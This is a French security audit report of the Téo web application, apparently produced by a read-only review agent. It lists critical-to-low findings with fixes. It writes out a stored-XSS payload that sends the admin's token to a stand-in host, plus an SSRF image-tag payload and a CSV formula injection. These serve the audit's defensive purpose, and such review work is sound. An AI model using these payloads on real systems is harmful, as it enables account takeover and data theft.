# Audit de sécurité applicatif de Téo — 31 décembre 2026

Audit en lecture seule du dépôt, réalisé par un agent de revue de sécurité (code, `npm audit`, `pip-audit`, tests dans un venv jetable, preuves de concept sur une base temporaire). Aucun fichier modifié, aucune connexion à la production pendant l'audit. Les chemins partent de la racine du dépôt (backend = `backend/app/`). « PoC » = reproduit en local.

**Verdict : à corriger avant l'installation chez le client.** 3 constats critiques dans le code, 1 bug de production confirmé (U2), et un piège d'installation (C3).

## Vérifications faites ensuite sur la production Railway (31/12, sans rien modifier)

| Point | Résultat |
|---|---|
| U1 fichiers hors volume | **Sans objet en production** : `SCIC_DATA_DIR=/data`, `SCIC_DATABASE_URL=sqlite:////data/scic.db` ; `/data/documents` (236 Ko), `/data/factures`, `/data/attachments` sont sur le volume ; `/app/app/data` est vide. Reste vrai pour l'installation NAS (défauts du Dockerfile et de compose). |
| U2 pypdf | **Confirmé en production : pypdf 7.4.2.** Les deux tests de signature et d'annotation PDF échouent avec cette version (`DeprecationError: replace_contents`). La signature et l'annotation de PDF sont donc très probablement cassées en production depuis le redéploiement du 24/11/2026. |
| E5 clé JWT | `SCIC_SECRET_KEY` définie, 64 caractères, différente de la valeur par défaut du code. |
| E7 dépendances | python-multipart 0.0.12 et python-jose 3.5.0 en production, comme dans le dépôt. |
| CORS | Liste explicite de 4 origines, pas de `*`. |

## À lire avant tout redéploiement

### U1. Fichiers probablement stockés hors du volume (critique pour l'installation NAS)
`config.py:9` ; `backend/Dockerfile:14-18` ; `docker-compose.yml:7-10`
- `data_dir` vaut par défaut `/app/app/data`, alors que le volume est `/data`. Seule la base est redirigée par défaut.
- Sans `SCIC_DATA_DIR`, documents signés, pièces jointes et factures émises seraient effacés à chaque redéploiement ; une facture disparue est régénérée à la volée avec l'identité actuelle (`factures.py:294`).
- Correction : `ENV SCIC_DATA_DIR=/data/fichiers` dans le Dockerfile et dans compose. Sur une instance existante, sauvegarder puis migrer les fichiers avant de changer la variable.

### U2. Une reconstruction casse la signature et l'annotation PDF (élevée, **actif en production**)
`backend/requirements.txt:11` ; `pdf_outils.py:~215` (`page.merge_page`)
- `pypdf>=5.0` installe pypdf 7.4.2 ; les tests de signature et d'annotation échouent.
- Correction : `pypdf>=6.20,<7`, sans risque, puis figer les dépendances (fichier de verrouillage). Le `backend/.venv` local est cassé (`pydantic_core` n'importe pas).

## Critiques

### C1. XSS stockée : un compte « lecture » peut voler le jeton admin
`routers/notifications.py:75-96` ; `frontend/components/notifications-bell.tsx:74`
- `POST /api/notifications` accepte un `dict` libre : tout destinataire et tout `url_action`.
- Scénario : le compte lecture envoie à l'admin « Facture à valider » avec `url_action: "javascript:fetch('https://x/?t='+localStorage.scic_token)"`. L'admin clique. PoC : l'API répond 200 ; l'exécution navigateur n'a pas été testée. Aucune CSP. Une URL `https://` permet aussi un hameçonnage.
- Correction : supprimer la route (aucun appel dans `lib/api.ts`). Côté front : `if (n.url_action?.startsWith("/") && !n.url_action.startsWith("//")) router.push(n.url_action)`. Automatique sans risque : oui.

### C2. Scénarios : écriture et suppression ouvertes au rôle lecture
`routers/scenarios.py:27, 48, 74, 94`
- Aucun `require_saisie` sur PUT, PATCH, duplication et DELETE. PoC : 200 avec le compte lecture, y compris sur le scénario de référence, sans trace au journal.
- Le test `test_routes_protegees.py` passe à tort (il vise la suppression de la référence, refusée pour une autre raison).
- Correction : `user: User = Depends(require_saisie)` sur les 4 routes, plus une entrée `AuditLog`. Automatique sans risque : oui.

### C3. Installation NAS : le frontend enverrait les données du client vers le backend Railway de l'éditeur
`frontend/Dockerfile:14-15` ; `docker-compose.yml:16-22`
- Next fige les rewrites au build ; compose passe `NEXT_PUBLIC_API_URL` en `environment`, pas en `build.args`. La valeur par défaut `https://backend-production-0478.up.railway.app` est donc compilée.
- Correction : `build: { context: ./frontend, args: { NEXT_PUBLIC_API_URL: "http://backend:8000" } }` dans compose. Automatique sans risque : oui pour compose.

## Élevées

### E1. Un simple lecteur d'un document peut le modifier
`routers/documents.py:304` (nouvelle version), `:388` (annoter)
- Les deux routes ne vérifient que le droit de lecture ; une annotation sans signature laisse `statut = "signe"` (`:428`). PoC : nouvelle version et suppression de page par le compte lecture.
- Correction : réserver au propriétaire, à l'admin ou au destinataire d'une tâche de signature active ; statut « brouillon » ou « modifié après signature » pour toute version non signée. Règle métier à valider.

### E2. Partage de documents : repartage et révocation inopérante
`routers/documents.py:39-46` ; `routers/taches.py:189-206`
- Tout lecteur peut créer une tâche sur le document, ce qui ajoute le destinataire à `partage_avec` ; toute tâche, même annulée, donne un accès permanent ; retirer le partage ne coupe rien (PoC).
- Correction : seuls propriétaire et admin ajoutent à `partage_avec` ; dans `peut_lire`, exclure `statut == "annulee"` et supprimer l'accès par tâche à la révocation.

### E3. Journal d'audit lisible et exportable par le rôle lecture
`routers/audit.py:15, 52, 59`
- IP, navigateurs, identifiants tentés (parfois un mot de passe tapé dans le mauvais champ), titres privés exposés ; le registre RGPD annonce « réservé admin » (`rgpd.py:54`).
- Correction : `dependencies=[Depends(require_admin)]` sur le routeur ; vérifier que la page `/audit` gère le 403. Automatique sans risque : oui.

### E4. Aucune protection contre la force brute, aucune politique de mot de passe
`routers/auth.py:14-33` ; `routers/users.py:24, 35, 110`
- PoC : 30 échecs d'affilée sans blocage ; mot de passe vide accepté à la création ; identifiant journalisé sans limite de longueur (remplissage disque) ; temps de réponse révélant l'existence d'un compte ; aucune route de changement de mot de passe, pas de 2FA.
- Correction : `password: str = Field(min_length=12, max_length=72)`, limite par IP et par compte, `form.username[:64]` dans le journal.

### E5. Comptes par défaut et secret JWT public
`auth.py:126-143` ; `config.py:11` ; `docker-compose.yml:8`
- Toute base vide crée `admin`, `saisie`, `lecture` avec des mots de passe documentés. Si `SCIC_SECRET_KEY` manque, la clé par défaut du dépôt permet de forger un jeton admin (vérifié : en production la clé est définie).
- Correction : refuser de démarrer si la clé est absente ou faible ; `${SCIC_SECRET_KEY:?obligatoire}` dans compose ; admin créé avec `SCIC_ADMIN_PASSWORD`, sans comptes saisie/lecture. Les tests utilisent ces comptes : à adapter.

### E6. Jetons survivant au changement de mot de passe et à la recréation d'un compte
`auth.py:63-66, 85` ; `routers/users.py:126`
- Jeton lié au nom d'utilisateur, 24 h, sans révocation ; recréer un compte au même nom redonne vie à l'ancien jeton et hérite documents, tâches et signature manuscrite (PoC). La désactivation, elle, coupe bien l'accès.
- Correction : `token_version` sur `User`, mis dans le jeton et comparé ; désactiver au lieu de supprimer, ou interdire la réutilisation d'un nom (migration dans `db.py`).

### E7. Dépendances vulnérables
`frontend/package.json:12` ; `backend/requirements.txt:13-14`
- Next 14.2.x : déni de service via Server Components, request smuggling dans les rewrites (GHSA-ggv3-7p47-pfv8) ; avis RCE sur `/_next/image` (actif par défaut même sans `next/image`). Mesure immédiate : `images: { unoptimized: true }` ; passer à 14.2.35 puis à une majeure corrigée.
- python-multipart 0.0.12 : 7 avis, corrigés en 0.0.31 ; route de connexion anonyme exposée. python-jose : vulnérable (PYSEC-2024-232/233, PYSEC-2026-4298), remplacer par PyJWT. Pillow 13.0.0 : CVE-2026-137940 sans correctif indiqué. `node:20-alpine` en fin de vie : passer à Node 22 ou 24.

## Moyennes

- **M1. Balises ReportLab non échappées dans la synthèse PDF** (`excel/pdf_synthese.py:64, 69, 148-156`) : un nom de scénario `<img src="http://hote-interne/…">` fait émettre une requête par le serveur (SSRF, PoC). Correction : `xml.sax.saxutils.escape` sur chaque valeur saisie, `reportlab.rl_config.trustedSchemes = []`.
- **M2. Injection de formules CSV/Excel** (`audit.py:66` ; `factures.py:95` ; `projet.py:342-359` ; exports BRS et simulateur) : identifiant `=HYPERLINK(...)` repris tel quel dans `audit.csv` (PoC). Correction : apostrophe devant `= + - @`, tabulation, retour chariot ; `cell.data_type = "s"` dans openpyxl.
- **M3. Déni de service authentifié** (`scenarios.py:27, 225` ; `documents.py:191, 308` ; `attachments.py:51` ; `imports.py:29, 110, 235`) : `duree_projection_ans` non bornée, fichiers lus en mémoire avant contrôle de taille, imports sans limite. Correction : borner (60 ans), `await file.read(MAX+1)`, `defusedxml`.
- **M4. Adresses IP falsifiables** (`auth.py:41` ; `frontend/middleware.ts:7-12` ; `documents.py:431` ; `deploy/Caddyfile:9-15`) : le certificat de signature enregistre l'adresse du relais ; `x-teo-client-ip` accepté tel quel sur appel direct. Correction : `infos_client(request)["ip"]` pour la signature ; `header_up -X-Teo-Client-IP` dans Caddy ; secret partagé Next/backend.
- **M5. Registre RGPD inexact** (`rgpd.py:34-41, 73`) : annonce hébergement en France, aucun transfert hors UE, sauvegardes chiffrées, « pas de PII en base » ; la production est sur Railway US et les notes de ménages sont en texte libre. DPO et DPIA à faire. Urgent sur le plan juridique.
- **M6. Traçabilité** (`exports.py:86-201` ; `brs.py` export ; `attachments.py:91`) : exports journalisés comme « system » ; export BRS et téléchargements non journalisés. Correction : passer `user.username` à l'`AuditLog`.
- **M7. Preuve de signature effaçable** (`documents.py:280-300, 388`) : le propriétaire peut supprimer un document signé avec son journal ; signature sans ressaisie du mot de passe ; une annotation texte peut imiter la mention de signature. Correction : archiver au lieu de supprimer, redemander le mot de passe.
- **M8. Conteneurs** : root, pas de `.dockerignore` (un build sur le NAS peut embarquer `.env`, `node_modules`, `app/data`), `npm install` au lieu de `npm ci`, `build-essential` et `curl` dans l'image, pas de `no-new-privileges` ni de limites.
- **M9. Sauvegarde NAS inopérante** (`deploy/DEPLOY.md`) : appelle `sqlite3`, absent de `python:slim` ; ignore documents, pièces jointes et factures ; pas de chiffrement. Correction : `sqlite3.Connection.backup` en Python, archive du dossier de données, chiffrée, avec test de restauration.
- **M10. En-têtes de sécurité absents** (`frontend/next.config.mjs`) : ni CSP, ni `X-Frame-Options`, ni HSTS, ni `nosniff` hors Caddyfile. Correction : `headers()` dans Next.

## Faibles

- **F1.** `/docs` et `/openapi.json` anonymes (`main.py:52` ; `Caddyfile:17-23`) : `docs_url=None, openapi_url=None` en production.
- **F2.** Jeton dans `localStorage` et cookie non `HttpOnly` (`frontend/lib/auth.ts:34-45`) : cookie `HttpOnly` posé par le serveur + CSRF (refonte).
- **F3.** Le rôle lecture voit projets, clients et montants de factures (`projets.py:238, 454`) alors que `/api/factures` exige saisie. À trancher.
- **F4.** Factures : PDF écrit avant le commit (`factures.py:233`) ; préfixe saisi par l'admin dans le chemin sans validation ; montants `inf`/`nan` acceptés.
- **F5.** Noms de scénario avec `\` dans les entrées ZIP (`exports.py:156`) ; `\r` non échappé dans l'export ICS (`agenda.py:127`).
- **F6.** Rien n'empêche de rétrograder ou désactiver le dernier admin ; réinitialisation de mot de passe non journalisée (`users.py:91-118`).
- **F7.** Logs Caddy dits anonymisés, non anonymisés (`Caddyfile:40-47`).

## Tableau récapitulatif

| N° | Gravité | Constat | Correction auto sans risque |
|---|---|---|---|
| U2 | Élevée, **actif en prod** | pypdf 7 casse la signature PDF | Oui (épingler, redéployer) |
| C1 | Critique | XSS par notification | Oui |
| C2 | Critique | Scénarios modifiables en lecture | Oui |
| C3 | Critique (installation NAS) | Frontend pointant vers Railway | Oui (compose) |
| U1 | Critique (NAS seulement) | Fichiers hors volume | Non, migrer d'abord |
| E1 | Élevée | Lecteur modifiant un document | Non |
| E2 | Élevée | Repartage et révocation | Non |
| E3 | Élevée | Journal d'audit en lecture | Oui |
| E4 | Élevée | Force brute, mots de passe | Partielle |
| E5 | Élevée | Comptes et secret par défaut | Non |
| E6 | Élevée | Jetons non révoqués | Non |
| E7 | Élevée | Dépendances vulnérables | Partielle |
| M1 à M10 | Moyenne | Voir ci-dessus | Variable |
| F1 à F7 | Faible | Voir ci-dessus | Variable |

**Ordre conseillé :** U2 (bug en prod), puis C2 + C1 + E3 en un seul correctif, puis E7 (python-multipart, Next 14.2.35, `images.unoptimized`), puis C3 + U1 + M8 + M9 avant toute installation NAS, puis E4/E5/E6 et le volet RGPD (M5).

## Points vérifiés sans problème

- Toutes les routes hors `/api/auth/login` et `/api/health` exigent un compte actif ; `users` réservé à l'admin sauf l'annuaire ; aucun hash exposé.
- Factures : création, modification, émission, paiement et avoir réservés à l'admin ; une facture émise n'est ni modifiable ni supprimable.
- Référentiels, modèles, parcours, identité : écriture admin. Operations, phases, agenda, imports, projet, brs, pièces jointes, simulations : rôle saisie. Suppression d'opération et de projet : admin.
- Notifications (lecture, marquage) et tâches : contrôle du propriétaire. Porte-documents : accès direct par identifiant refusé à un tiers (sous réserve de E2).
- JWT HS256 fixé, rôle relu en base, compte désactivé rejeté, bcrypt. Aucune injection SQL (ORM partout). Aucun `dangerouslySetInnerHTML`, `innerHTML`, `eval`, Server Action.
- Téléversements : pas de traversée de chemin, type de parent en liste blanche, téléchargement en pièce jointe. Contrats et factures PDF : valeurs échappées.
- CORS : liste explicite (4 origines en production). Compose : ports liés à `127.0.0.1`. `.gitignore` couvre `.env`, bases et clés ; aucune base ni clé privée vue dans l'historique git.

**Non couvert :** sauvegardes réelles de Railway, test dans un navigateur, historique git complet, moteurs de calcul.
